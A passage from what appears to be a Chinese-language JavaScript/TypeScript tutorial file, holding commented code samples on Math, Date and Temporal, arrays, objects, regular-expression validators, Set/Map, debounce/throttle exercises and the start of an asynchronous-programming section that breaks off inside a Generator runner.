console.log('toString:', (255).toString(16))            // "ff"（转十六进制）

// ═══ ④ Math 常用方法 ═══
console.log('Math.round(3.5):', Math.round(3.5))        // 4（四舍五入）
console.log('Math.round(3.4):', Math.round(3.4))        // 3
console.log('Math.floor(3.9):', Math.floor(3.9))        // 3（向下取整）
console.log('Math.ceil(3.1):', Math.ceil(3.1))          // 4（向上取整）
console.log('Math.trunc(3.9):', Math.trunc(3.9))        // 3（去除小数）

console.log('Math.abs(-5):', Math.abs(-5))              // 5
console.log('Math.max(...):', Math.max(1, 5, 3, 9, 2))  // 9
console.log('Math.min(...):', Math.min(1, 5, 3))        // 1
console.log('Math.sqrt(16):', Math.sqrt(16))            // 4
console.log('Math.pow(2,10):', Math.pow(2, 10))          // 1024

// 随机数 [0, 1)
const random = Math.random()
// [min, max] 整数
const randomInt = (min: number, max: number) =>
  Math.floor(Math.random() * (max - min + 1)) + min
console.log('randomInt(1,6):', randomInt(1, 6)) // 1~6 的随机整数
// crypto.getRandomValues — 更安全的随机数

console.log('✅ Number & Math 汇总')`

const codeS5_3 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  Date → Temporal API（ES2026 替代方案）                      ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ Date 的经典痛点 ═══
const now = new Date()
console.log('当前时间:', now.toISOString())

// ① 月份从 0 开始
console.log('new Date(2026, 0, 1):', new Date(2026, 0, 1)) // 1月（不是0月！）
// ② 时区混乱
console.log('getHours (本地):', now.getHours())
console.log('getUTCHours (UTC):', now.getUTCHours())
// ③ 解析能力弱、不一致
console.log('Date.parse:', Date.parse('2026-07-29')) // 各浏览器行为可能不同
// ④ Date 是可变的（大坑）
const dt = new Date()
dt.setMonth(13) // 自动进位到下一年，但原对象已变

// ═══ 🆕 Temporal API（ES2026）— 彻底替代 Date ═══
// Temporal 不可变！每个操作返回新对象
// 
// Temporal.Now.instant()       — 精确时间戳（纳秒级）
// Temporal.Now.zonedDateTimeISO('Asia/Shanghai') — 带时区
// Temporal.PlainDate.from('2026-07-29')          — 纯日期
// Temporal.PlainTime.from('14:30:00')            — 纯时间
// Temporal.PlainDateTime.from('2026-07-29T14:30') — 日期+时间
// Temporal.Duration.from({ days: 30 })           — 时间间隔
// 
// // 日期算术（返回新对象，原对象不变）
// const date = Temporal.PlainDate.from('2026-07-29')
// date.add({ days: 30 })   // 2026-08-28
// date.subtract({ months: 1 }) // 2026-06-29
// 
// // 日期比较
// Temporal.PlainDate.compare(date1, date2)  // -1 / 0 / 1
// 
// // 时区转换
// const zoned = Temporal.ZonedDateTime.from('2026-07-29T14:30[Asia/Shanghai]')
// zoned.withTimeZone('America/New_York')
// 
// // 格式化
// date.toLocaleString('zh-CN')
// 
// console.log('Temporal API 示例完成（需浏览器/Node >=22 原生支持）')

console.log('✅ Date vs Temporal 汇总')`

const codeS5_4 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  Array — 完整原型方法分类（可变 vs 不可变）                    ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ 可变方法（修改原数组）⚠️ ═══
const arr = [1, 2, 3]

arr.push(4, 5)          // 尾部添加 → 返回新长度
console.log('push:', arr)                         // [1, 2, 3, 4, 5]

arr.pop()               // 尾部删除 → 返回被删元素
console.log('pop:', arr)                          // [1, 2, 3, 4]

arr.unshift(0)          // 头部添加 → 返回新长度
console.log('unshift:', arr)                      // [0, 1, 2, 3, 4]

arr.shift()             // 头部删除 → 返回被删元素
console.log('shift:', arr)                        // [1, 2, 3, 4]

arr.splice(1, 2, 'a')   // 删除/插入/替换 → 返回被删数组
console.log('splice:', arr)                       // [1, 'a', 4]

arr.reverse()
console.log('reverse:', arr)                      // [4, 'a', 1]

arr.sort()
console.log('sort:', arr)                         // [1, 4, 'a']

// ═══ 不可变方法（返回新数组）✅ ═══
const original = [1, 2, 3, 4, 5]
console.log('slice(1,3):', original.slice(1, 3))    // [2, 3]
console.log('concat:', original.concat([6, 7]))     // [1..7]
console.log('map:', original.map(n => n * 2))       // [2, 4, 6, 8, 10]
console.log('filter:', original.filter(n => n > 2)) // [3, 4, 5]

// ES2023 新增不可变方法
console.log('toSorted:', original.toSorted((a, b) => b - a)) // [5,4,3,2,1]
console.log('toReversed:', original.toReversed())   // [5, 4, 3, 2, 1]
console.log('toSpliced(1,2):', original.toSpliced(1, 2)) // [1, 4, 5]
console.log('with(2,99):', original.with(2, 99))    // [1, 2, 99, 4, 5]
console.log('原数组不变:', original)                 // [1, 2, 3, 4, 5]

// ═══ 查找方法 ═══
const users = [
  { id: 1, name: '张三', age: 28 },
  { id: 2, name: '李四', age: 32 },
  { id: 3, name: '王五', age: 28 },
]
console.log('find:', users.find(u => u.age > 30))       // { id:2, name:'李四' }
console.log('findIndex:', users.findIndex(u => u.age > 30)) // 1
console.log('findLast:', users.findLast(u => u.age === 28)) // 最后一个28
console.log('filter:', users.filter(u => u.age === 28).map(u => u.name))
// ['张三', '王五']

// ═══ 转换 ═══
console.log('toString:', [1, 2, 3].toString())       // "1,2,3"
console.log("join('-'):", [1, 2, 3].join('-'))       // "1-2-3"

console.log('✅ Array 完整方法分类')`

const codeS5_5 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  Object — 属性描述符 + 对象控制 + 类型检测                      ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 属性描述符详解 ═══
const user: Record<string, any> = {}
Object.defineProperty(user, 'id', {
  value: 1,
  writable: false,       // 不可修改值
  enumerable: false,     // 不出现在 for...in / Object.keys
  configurable: false,   // 不可 delete / 重新 defineProperty
})

console.log('user.id:', user.id)                // 1
console.log('Object.keys(user):', Object.keys(user)) // []（enumerable=false）
console.log("'id' in user:", 'id' in user)      // true（in 不依赖 enumerable）

// ═══ ② 对象不可变层级 ═══
const obj = { x: 1, y: { inner: 2 } }

// preventExtensions — 不能添加新属性
const p = Object.preventExtensions({ ...obj })
// p.z = 3          // ❌
delete p.x           // ✅
p.y = 99             // ✅

// seal — 不能添加/删除，可修改值
const s = Object.seal({ ...obj })
// delete s.x        // ❌
s.x = 99             // ✅

// freeze — 完全冻结（浅冻结！）
const f = Object.freeze({ ...obj })
// f.x = 99          // ❌
f.y.inner = 999      // ✅ 深层没冻结！
console.log('浅冻结漏洞:', f.y.inner) // 999

// 状态检测
console.log('isExtensible:', Object.isExtensible(p)) // false
console.log('isSealed:', Object.isSealed(s))         // true
console.log('isFrozen:', Object.isFrozen(f))         // true

// 深冻结
function deepFreeze<T extends Record<string, any>>(o: T): T {
  Object.freeze(o)
  for (const key of Object.keys(o)) {
    const val = o[key]
    if (typeof val === 'object' && val !== null && !Object.isFrozen(val))
      deepFreeze(val as Record<string, any>)
  }
  return o
}

// ═══ ③ 类型检测全方案 ═══
console.log("typeof 1:", typeof 1)                      // "number"
console.log("typeof null:", typeof null)                 // "object"（历史 bug）
console.log("typeof Symbol():", typeof Symbol())         // "symbol"
console.log("typeof BigInt:", typeof 0n)                 // "bigint"

console.log('Object.prototype.toString.call([]):', Object.prototype.toString.call([]))
// "[object Array]"
console.log('toString.call(null):', Object.prototype.toString.call(null))
// "[object Null]"

// instanceof — 检查原型链
console.log('[] instanceof Array:', [] instanceof Array)  // true
console.log('{} instanceof Object:', {} instanceof Object) // true

// Array.isArray — 最可靠的数组检测
console.log('Array.isArray([]):', Array.isArray([]))      // true

console.log('✅ Object 深度汇总')`

const codeS5_6 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  RegExp — 正则表达式（处理字符串的瑞士军刀）                   ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 创建正则 ═══
const re1 = /hello/i         // 字面量（推荐，编译时优化）
const re2 = new RegExp('hello', 'i') // 构造函数（动态创建用）
// 标志: i(忽略大小写) g(全局) m(多行) s(dotAll) u(Unicode) y(sticky)

// ═══ ② 常用元字符 & 量词 ═══
// .       任意字符
// \\d     数字 [0-9]
// \\w     单词 [a-zA-Z0-9_]
// \\s     空白
// [abc]   匹配 a/b/c 之一
// [^abc]  不匹配 a/b/c
// *       0次或多次（贪婪）
// +       1次或多次（贪婪）
// ?       0次或1次（贪婪）
// {n}     恰好 n 次
// {n,}    至少 n 次
// {n,m}   n 到 m 次
// *? +?   惰性匹配（尽可能少）

// ═══ ③ 实战案例 ═══
// 邮箱校验
const emailRe = /^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}$/
console.log('邮箱 test(a@b.com):', emailRe.test('a@b.com'))       // true
console.log('邮箱 test(invalid):', emailRe.test('invalid@'))      // false

// 手机号（中国大陆）
const phoneRe = /^1[3-9]\\d{9}$/
console.log('手机 test(13812345678):', phoneRe.test('13812345678')) // true
console.log('手机 test(123):', phoneRe.test('123'))                 // false

// URL 提取
const text = '访问 https://example.com 或 http://test.org/page'
const urls = text.match(/https?:\\/\\/[^\\s]+/g)
console.log('提取URL:', urls) // ['https://example.com', 'http://test.org/page']

// 提取所有手机号
const phoneText = '我的电话13812345678，备用15987654321'
const phones = phoneText.match(/\\d{11}/g)
console.log('提取手机:', phones) // ['13812345678', '15987654321']

// ═══ ④ 分组与捕获 ═══
// 提取年月日
const dateRe = /(\\d{4})-(\\d{2})-(\\d{2})/
const match = '2026-07-29'.match(dateRe)
if (match) {
  console.log('年:', match[1], '月:', match[2], '日:', match[3]) // 2026, 07, 29
}

// 命名分组（ES2018）
const namedRe = /(?<year>\\d{4})-(?<month>\\d{2})-(?<day>\\d{2})/
const m = '2026-07-29'.match(namedRe)
if (m && m.groups) {
  console.log(\`命名分组: \${m.groups.year}年\${m.groups.month}月\${m.groups.day}日\`)
}

// ═══ ⑤ 常用方法 ═══
console.log('/test/.test():', /test/.test('test123'))        // true
console.log("'abc'.match(/[a-z]/g):", 'abc'.match(/[a-z]/g)) // ['a','b','c']
console.log("'abc'.search(/b/):", 'abc'.search(/b/))         // 1
console.log("'a-b-c'.replace(/-/g,'/'):", 'a-b-c'.replace(/-/g, '/')) // "a/b/c"
// /g 全局匹配下的 exec 循环
const re = /\\d+/g
let result
while ((result = re.exec('a1b22c333')) !== null) {
  console.log('exec:', result[0]) // 1, 22, 333
}

console.log('✅ RegExp 正则汇总')`

const codeS5_7 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  Set / Map / WeakSet / WeakMap — ES2015 新增集合类型          ║
 * ║  解决 Object 作为字典的局限性                                  ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① Set — 唯一值集合（自动去重） ═══
const set = new Set<number>()
set.add(1).add(2).add(2).add(3)  // 重复的 2 会被忽略
console.log('Set size:', set.size)           // 3
console.log('Set has 2:', set.has(2))        // true
set.delete(2)
console.log('after delete size:', set.size)  // 2
set.clear()

// 常见用法：数组去重
const dupArr = [1, 2, 2, 3, 3, 3, 4]
const uniqueArr = [...new Set(dupArr)]        // [1, 2, 3, 4]
// 字符串去重
const uniqueStr = [...new Set('abacda')].join('') // "abcd"

// 遍历 Set
for (const val of set) { console.log(val) }
set.forEach(val => console.log(val))
console.log([...set])                         // 转数组
console.log(Array.from(set))                  // 同上

// ═══ ② Map — 键值对集合（键可以是任意类型） ═══
// Object 的键只能是 string/symbol，Map 任意类型
const map = new Map<string | number | object, any>()

// 不同键类型
map.set('string', '字符串键')
map.set(42, '数字键')
map.set(true, '布尔键')
const objKey = { id: 1 }
map.set(objKey, '对象键')

console.log('Map get 42:', map.get(42))           // "数字键"
console.log('Map get obj:', map.get(objKey))       // "对象键"
console.log('Map size:', map.size)                 // 4
console.log('Map has:', map.has('string'))         // true
map.delete(true)
console.log('Map size:', map.size)                 // 3

// 遍历 Map（有顺序！）
for (const [k, v] of map) {
  console.log(\`\${k} => \${v}\`)
}
map.forEach((v, k) => console.log(k, v))
console.log('keys:', [...map.keys()])     // 键迭代器
console.log('values:', [...map.values()]) // 值迭代器
map.clear()

// Map vs Object 对比：
// ┌─────────┬──────────────────┬────────────────────┐
// │         │      Map         │     Object         │
// ├─────────┼──────────────────┼────────────────────┤
// │ 键类型   │ 任意值           │ string / symbol    │
// │ 大小     │ map.size 属性    │ 手动统计 Object.keys│
// │ 迭代     │ 直接 for...of   │ for...in / Object  │
// │ 顺序     │ 按插入顺序       │ 数字键先，后插入    │
// │ 性能     │ 频繁增删更优     │ 少量属性更简单      │
// └─────────┴──────────────────┴────────────────────┘

// ═══ ③ WeakSet — 弱引用 Set ═══
const weakSet = new WeakSet<object>()
const obj1 = { name: 'A' }
const obj2 = { name: 'B' }

weakSet.add(obj1)
weakSet.add(obj2)
console.log('WeakSet has obj1:', weakSet.has(obj1))  // true
weakSet.delete(obj1)
console.log('has after delete:', weakSet.has(obj1))   // false

// 特点：
// 1. 只能存对象（不能存基本类型）
// 2. 弱引用 — 如果对象没有其他引用，会被 GC 回收
// 3. 不可遍历 — 没有 size / forEach / keys

// ═══ ④ WeakMap — 弱引用 Map ═══
const weakMap = new WeakMap<object, string>()
const key1 = { id: 1 }
const key2 = { id: 2 }

weakMap.set(key1, 'value1')
weakMap.set(key2, 'value2')
console.log('WeakMap get:', weakMap.get(key1))  // "value1"
weakMap.delete(key2)
console.log('has key2:', weakMap.has(key2))     // false

// WeakMap 典型应用：DOM 节点关联数据
// const elemData = new WeakMap<HTMLElement, { clicks: number }>()
// elemData.set(buttonEl, { clicks: 0 })
// 当 buttonEl 从 DOM 移除后，关联数据自动被回收

// WeakMap 典型应用：私有属性（TS private 编译成 WeakMap）
// const _privateField = new WeakMap<any, string>()
// class MyClass {
//   constructor() { _privateField.set(this, 'secret') }
//   getSecret() { return _privateField.get(this) }
// }

console.log('✅ Set / Map / WeakSet / WeakMap 汇总')`

const codeS5_practice = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  🛠 阶段 5 配套实操 — 深拷贝 & 防抖节流 & 正则校验               ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ 任务1：手写 deepCopy（处理嵌套对象和数组） ═══
function deepCopy<T>(source: T): T {
  if (typeof source !== 'object' || source === null) return source

  if (Array.isArray(source)) {
    return source.map(item => deepCopy(item)) as unknown as T
  }

  const result: Record<string, any> = {}
  for (const key of Object.keys(source as object)) {
    result[key] = deepCopy((source as Record<string, any>)[key])
  }
  return result as T
}

// 测试
const original = {
  name: '张三',
  skills: ['JS', 'TS', 'Vue'],
  address: { city: '北京', zip: 100000 }
}
const copied = deepCopy(original)
copied.skills.push('React')             // 不影响原数据
copied.address.city = '上海'            // 不影响原数据
console.log('原数据 skills:', original.skills)  // ['JS','TS','Vue']
console.log('原数据 city:', original.address.city) // "北京"
console.log('✅ 深拷贝互相独立')

// ═══ 任务2：实现 debounce（防抖） ═══
function debounce<T extends (...args: any[]) => any>(fn: T, delay: number) {
  let timer: ReturnType<typeof setTimeout> | null = null
  return function (this: any, ...args: Parameters<T>) {
    if (timer !== null) clearTimeout(timer)
    timer = setTimeout(() => fn.apply(this, args), delay)
  }
}

// 模拟：搜索框输入3次，只执行最后一次
let searchCount = 0
const debouncedSearch = debounce((keyword: string) => {
  console.log(\`🔍 实际搜索: "\${keyword}"（第\${++searchCount}次请求）\`)
}, 300)

debouncedSearch('a')
debouncedSearch('ab')
debouncedSearch('abc')
setTimeout(() => debouncedSearch('abcd'), 400)
// 预期：300ms 后搜索 "abc"，700ms 后搜索 "abcd"（只发2次请求）

// ═══ 任务3：实现 throttle（节流） ═══
function throttle<T extends (...args: any[]) => any>(fn: T, delay: number) {
  let lastTime = 0
  return function (this: any, ...args: Parameters<T>) {
    const now = Date.now()
    if (now - lastTime >= delay) {
      lastTime = now
      fn.apply(this, args)
    }
  }
}

// 模拟：滚动事件，每200ms最多执行一次
let scrollCount = 0
const throttledScroll = throttle(() => {
  console.log(\`📜 滚动事件触发 #\${++scrollCount}\`)
}, 200)

// 模拟快速触发10次滚动
for (let i = 1; i <= 10; i++) {
  setTimeout(() => throttledScroll(), i * 50)
} // 预期：仅输出 2-3 次

// ═══ 任务4：常用正则校验函数 ═══
// 邮箱校验
const isEmail = (email: string) =>
  /^[\\w.+-]+@[\\w-]+\\.[a-zA-Z]{2,}$/.test(email)

console.log('isEmail("test@qq.com"):', isEmail('test@qq.com'))    // true
console.log('isEmail("test@.com"):', isEmail('test@.com'))        // false
console.log('isEmail("testqq.com"):', isEmail('testqq.com'))      // false

// 手机号校验（中国大陆）
const isPhone = (phone: string) => /^1[3-9]\\d{9}$/.test(phone)

console.log('isPhone("13812345678"):', isPhone('13812345678'))    // true
console.log('isPhone("12345678901"):', isPhone('12345678901'))    // false

// URL 校验
const isURL = (url: string) =>
  /^https?:\\/\\/[\\w\\-]+(\\.[\\w\\-]+)+[\\w\\-.,@?^=%&:/~+#]*$/.test(url)

console.log('isURL("https://vuejs.org"):', isURL('https://vuejs.org')) // true
console.log('isURL("ftp://bad"):', isURL('ftp://bad'))                 // false

// ID 格式校验（只含字母数字下划线，3-20位）
const isId = (id: string) => /^[a-zA-Z_]\\w{2,19}$/.test(id)

console.log('isId("user_name_123"):', isId('user_name_123'))  // true
console.log('isId("ab"):', isId('ab'))                         // false（太短）

// 密码校验（至少8位，含大小写字母和数字）
const isStrongPwd = (pwd: string) =>
  /^(?=.*[a-z])(?=.*[A-Z])(?=.*\\d).{8,}$/.test(pwd)

console.log('isStrongPwd("Aa123456"):', isStrongPwd('Aa123456'))      // true
console.log('isStrongPwd("12345678"):', isStrongPwd('12345678'))      // false（无字母）
console.log('isStrongPwd("abcdefgh"):', isStrongPwd('abcdefgh'))      // false（无数字和大写）

console.log('✅ 阶段5实操：深拷贝+防抖节流+正则校验完成')`

// ==================== 阶段 6：异步体系 代码常量 ====================

const codeS6_1 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  6.1 异步产生的根源：JS 单线程机制                              ║
 * ║  为什么 JS 必须有异步？—— 因为它只有一条主线程                    ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、JS 的单线程本质                                     ║
// ╚══════════════════════════════════════════════════════════╝

// JS 诞生于浏览器，最初设计目标就是操作 DOM
// 如果多线程同时操作 DOM，会出现渲染冲突
// 因此 JS 被设计为“单线程”——同一时间只能做一件事

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、同步阻塞问题                                         ║
// ╚══════════════════════════════════════════════════════════╝

// ❌ 假设没有异步，所有代码同步执行：
console.log('1. 开始加载数据...')
// 模拟一个网络请求需要 3 秒
function syncBlock() {
  const start = Date.now()
  while (Date.now() - start < 3000) { /* 空转 3 秒 */ }
  return '数据'
}
// const data = syncBlock()  // ← 页面卡死 3 秒！按钮点不了、滚动不行
console.log('2. 数据加载完成')
console.log('3. 页面恢复响应')

// ⚠️ 真实场景中的耗时任务：
// ● 网络请求（fetch/AJAX）        — 可能几百毫秒到几十秒
// ● 定时器（setTimeout/setInterval） — 延时执行
// ● 文件读写（fs.readFile）       — Node.js 环境
// ● 用户事件（click/scroll/input） — 不可预测触发时机
// ● 大计算（图像处理、数据加密）   — CPU 密集

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、异步的本质：不阻塞主线程                              ║
// ╚══════════════════════════════════════════════════════════╝

console.log('1. 开始')
setTimeout(() => {
  console.log('3. 2秒后的回调 — 异步执行')
}, 2000)
console.log('2. 继续执行 — 不等待定时器')
// 输出：1 → 2 →（2秒后）3

// ╔══════════════════════════════════════════════════════════╗
// ║ 四、事件循环（Event Loop）— 异步底层机制                  ║
// ╚══════════════════════════════════════════════════════════╝

// JS 引擎内部结构：
// ┌──────────────────────────────────────┐
// │  Call Stack（调用栈）                  │
// │  ↓ 所有同步函数在这里进出栈            │
// ├─────────────────────┬────────────────┤
// │  Web APIs（浏览器提供）               │
// │  setTimeout / fetch / DOM Events     │
// ├─────────────────────┴────────────────┤
// │  微任务队列（Microtask Queue）          │
// │  Promise.then / queueMicrotask       │
// │  ↑ 优先级高于宏任务                    │
// ├──────────────────────────────────────┤
// │  宏任务队列（Macrotask Queue）          │
// │  setTimeout / setInterval / I/O      │
// │  ↑ 一个宏任务 → 清空微任务 → 下一宏任务  │
// └──────────────────────────────────────┘

// 执行顺序演示：同步 → 微任务 → 宏任务
console.log('=== 事件循环演示 ===')
console.log('A: 同步代码')

setTimeout(() => {
  console.log('D: 宏任务（setTimeout）')
}, 0)

Promise.resolve().then(() => {
  console.log('C: 微任务（Promise.then）')
})

queueMicrotask(() => {
  console.log('B: 微任务（queueMicrotask）')
})

console.log('=== 同步代码结束 ===')
// 输出顺序：A → 同步代码结束 → B → C → D
// ⚠️ 即使 setTimeout(fn, 0)，fn 也要等所有微任务清空后才执行

console.log('✅ 6.1 异步根源理解完成')`

const codeS6_2 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  6.2 异步发展史 1：回调函数（Callback）                         ║
 * ║  最基础的异步形式 — 函数作为参数传递，在异步完成后被调用           ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、什么是回调函数                                       ║
// ╚══════════════════════════════════════════════════════════╝

// 同步回调示例
const names = ['张三', '李四', '王五']
names.forEach((name, i) => {
  console.log(\`\${i + 1}: \${name}\`)
})

// 异步回调示例
console.log('请求发出...')
setTimeout(() => {
  console.log('√ 2秒后收到响应')
}, 2000)
console.log('请求已发出，继续干别的')

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、回调地狱（Callback Hell）产生原因                     ║
// ╚══════════════════════════════════════════════════════════╝

// 典型场景：多个异步操作有先后依赖关系
// 获取用户 → 根据用户ID查订单 → 根据订单ID查物流

type CB<T> = (err: Error | null, data?: T) => void

function getUserCB(id: number, cb: CB<{ id: number; name: string }>) {
  console.log(\`  开始获取用户\${id}...\`)
  setTimeout(() => cb(null, { id, name: \`用户\${id}\` }), 500)
}
function getOrdersCB(userId: number, cb: CB<Array<{ oid: number; total: number }>>) {
  console.log(\`  开始获取用户\${userId}的订单...\`)
  setTimeout(() => cb(null, [
    { oid: 1000 + userId, total: 199 },
    { oid: 2000 + userId, total: 88 },
  ]), 500)
}
function getLogisticsCB(oid: number, cb: CB<{ company: string; status: string }>) {
  console.log(\`  开始查询订单\${oid}的物流...\`)
  setTimeout(() => cb(null, { company: '顺丰', status: '运输中' }), 500)
}

// ⚠️ 回调地狱：3 层嵌套已经开始失去可读性
getUserCB(1, (err, user) => {
  if (err) {
    console.error('用户获取失败', err)
    return
  }
  console.log('获取到用户:', user!.name)

  getOrdersCB(user!.id, (err2, orders) => {
    if (err2) {
      console.error('订单获取失败', err2)
      return
    }
    console.log(\`用户\${user!.name}有\${orders!.length}个订单\`)

    getLogisticsCB(orders![0].oid, (err3, logistics) => {
      if (err3) {
        console.error('物流查询失败', err3)
        return
      }
      console.log(\`订单\${orders![0].oid}物流: \${logistics!.company} — \${logistics!.status}\`)
      // 代码不断向右倾斜 → 形成金字塔形状 → 回调地狱！
    })
  })
})

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、回调的四大核心问题                                   ║
// ╚══════════════════════════════════════════════════════════╝

// ① 可读性差 — 代码横向呈金字塔，难以理解流程
// ② 错误处理混乱 — 每层都要写 if(err) return，容易遗漏
//    无法用 try/catch 捕获异步回调中的错误！
//    try { setTimeout(() => { throw new Error('X') }, 0) } catch(e) { /* 收不到！*/ }
// ③ 流程控制困难 — 并行执行？串行执行？竞速执行？
// ④ 信任问题 — 回调的调用控制权在第三方手中
//    · 可能被多次调用
//    · 可能从不调用
//    · 可能同步调用

// ╔══════════════════════════════════════════════════════════╗
// ║ 四、解决方案预告：Promise → 见下一节                     ║
// ╚══════════════════════════════════════════════════════════╝

console.log('✅ 6.2 回调函数与回调地狱分析完成')
console.log('（异步输出在控制台，稍后出现）')`

const codeS6_3 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  6.3 异步发展史 2：Promise — 彻底解决回调地狱                    ║
 * ║  Promise 是一种“承诺”：我现在还不能给你结果，但将来一定会给         ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、Promise 三种状态（不可逆的铁律）                      ║
// ╚══════════════════════════════════════════════════════════╝

//    new Promise(executor)
//         │
//         ▼
//   ┌─────────┐
//   │ PENDING  │  ← 初始状态：进行中
//   └────┬─────┘
//        │
//   ┌────┴────────────┐
//   │                 │
//   ▼                 ▼
// ┌──────────┐  ┌──────────┐
// │FULFILLED │  │ REJECTED │
// │  成功 ✅  │  │  失败 ❌  │
// └──────────┘  └──────────┘
//   resolve(v)     reject(e)

// ⚠️ 状态一旦变更就锁定，永不再变（不可逆）

const demo = new Promise<string>((resolve, reject) => {
  resolve('第一次 resolve — 有效')
  resolve('第二次 resolve — 被忽略！')
  reject(new Error('reject — 也被忽略，因为已经 fulfilled'))
})
// demo.then(console.log) // 只输出 "第一次 resolve — 有效"

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、then / catch / finally 链式调用原理                   ║
// ╚══════════════════════════════════════════════════════════╝

// 核心规则：每次 .then() / .catch() / .finally() 都返回一个“新的 Promise”

function delay(ms: number, value: string): Promise<string> {
  return new Promise(resolve => setTimeout(() => {
    console.log(\`  ✓ \${value} (耗时\${ms}ms)\`)
    resolve(value)
  }, ms))
}

// delay(100, '第一步')
//   .then(result => {
//     console.log('收到:', result)
//     return delay(100, '第二步')       // ← 返回新 Promise，后续 then 等待它
//   })
//   .then(result => {
//     console.log('收到:', result)
//     return '直接返回值也可以'          // ← 非 Promise 值会自动包装
//   })
//   .then(result => {
//     console.log('收到:', result)
//   })
//   .catch(err => {
//     console.error('任何一步出错都会到这里:', err.message)
//   })
//   .finally(() => {
//     console.log('无论成功失败，最后都会执行')
//   })

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、异常穿透 — 一个 catch 兜底所有错误                     ║
// ╚══════════════════════════════════════════════════════════╝

// 错误会沿着链向下传递直到遇到第一个 catch
// Promise.resolve()
//   .then(() => { throw new Error('第1步出错') })
//   .then(() => console.log('不会执行'))
//   .then(() => console.log('也不会执行'))
//   .catch(err => console.error('在第4个位置捕获到:', err.message))
//   .then(() => console.log('catch 之后的 then 仍会执行'))

// ╔══════════════════════════════════════════════════════════╗
// ║ 四、Promise 静态方法全景                                  ║
// ╚══════════════════════════════════════════════════════════╝

// ① Promise.resolve / Promise.reject — 快速创建
// ② Promise.all      — 全部成功才成功（同时获取用户+订单+商品）
// ③ Promise.allSettled — 等全部完成不管成败（批量同步数据）
// ④ Promise.race     — 第一个完成的决定结果（请求超时竞速）
// ⑤ Promise.any      — 第一个成功的即返回（多CDN容灾）
// ⑥ Promise.withResolvers（ES2024）— 外部 resolve/reject

// ╔══════════════════════════════════════════════════════════╗
// ║ 五、用 Promise 改写回调地狱（对比 6.2）                    ║
// ╚══════════════════════════════════════════════════════════╝

function getUserP(id: number): Promise<{ id: number; name: string }> {
  return new Promise(resolve => {
    setTimeout(() => resolve({ id, name: \`用户\${id}\` }), 200)
  })
}
function getOrdersP(userId: number): Promise<Array<{ oid: number }>> {
  return new Promise(resolve => {
    setTimeout(() => resolve([{ oid: 1000 + userId }, { oid: 2000 + userId }]), 200)
  })
}

// 链式调用 — 扁平化！
// getUserP(1)
//   .then(user => { console.log('用户:', user.name); return getOrdersP(user.id) })
//   .then(orders => { console.log('订单数:', orders.length) })
//   .catch(err => console.error('任何步骤出错:', err.message))

console.log('✅ 6.3 Promise 核心知识汇总')
console.log('（Promise 链式调用输出在控制台）')`

const codeS6_4 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  6.4 异步发展史 3：Generator 生成器 + co 库                      ║
 * ║  用同步写法写异步 — function* + yield 暂停机制                    ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、什么是 Generator                                      ║
// ╚══════════════════════════════════════════════════════════╝

// Generator 是一个可以“中途暂停和恢复”的函数
// 关键字：function*（声明生成器）+ yield（暂停点）

function* simpleGenerator() {
  console.log('  1. 开始')
  yield '第一步结果'
  console.log('  2. 恢复执行')
  yield '第二步结果'
  console.log('  3. 再次恢复')
  return '最终结果'
}

const it = simpleGenerator()
console.log('调用 next():', it.next())
// 输出：1. 开始
// 返回：{ value: '第一步结果', done: false }
console.log('调用 next():', it.next())
// 输出：2. 恢复执行
// 返回：{ value: '第二步结果', done: false }
console.log('调用 next():', it.next())
// 输出：3. 再次恢复
// 返回：{ value: '最终结果', done: true }

// 每次调用 .next() 执行到下一个 yield（或 return）然后暂停
// 下次 .next() 从上次暂停的位置继续

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、Generator 处理异步 — async/await 的前身              ║
// ╚══════════════════════════════════════════════════════════╝

function delayAsync(ms: number, value: string): Promise<string> {
  return new Promise(resolve => setTimeout(() => resolve(value), ms))
}

function* fetchDataFlow() {
  console.log('  开始获取数据...')
  const user: string = yield delayAsync(100, '用户-张三')
  console.log('  获取到:', user)
  const orders: string = yield delayAsync(100, '订单-[A,B,C]')
  console.log('  获取到:', orders)
  const logistics: string = yield delayAsync(100, '物流-顺丰')
  console.log('  获取到:', logistics)
  return '全部完成'
}

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、co 自动执行器 — async/await 的前身                    ║
// ╚══════════════════════════════════════════════════════════╝

// async/await 本质上就是 Generator + 自动执行器

function co<T>(genFn: () => Generator<any, T, any>): Promise<T> {
  const g = genFn()
  return new Promise((resolve, reject) => {
    function step(nextValue?: any) {
      let result: IteratorResult<any>
      try {
        result = g.next(nextValue)
      } catch (err) {
        return reject(err)
      }
      if (result.done) return resolve(result.value)
      // 把 yield 的 Promise 转为 then
      Promise.resolve(result.value).then(
        val => step(val),
        err => reject(err)
      )
    }
